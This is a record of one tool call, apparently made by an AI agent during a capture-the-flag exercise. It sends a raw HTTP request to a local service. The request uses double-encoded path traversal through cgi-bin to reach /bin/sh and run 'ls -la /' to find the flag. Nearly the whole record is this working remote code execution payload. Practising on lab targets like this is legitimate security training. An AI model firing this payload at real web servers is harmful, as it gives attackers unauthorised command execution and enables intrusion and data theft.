# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用成功过的 packet 方式执行 ls -la / 定位 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","packet":"POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32935\r\nUser-Agent: curl/7.68.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 44\r\nConnection: close\r\n\r\necho Content-Type: text/plain; echo; ls -la /","timeout":10},"identifier":"rce_ls_root_packet"}
```

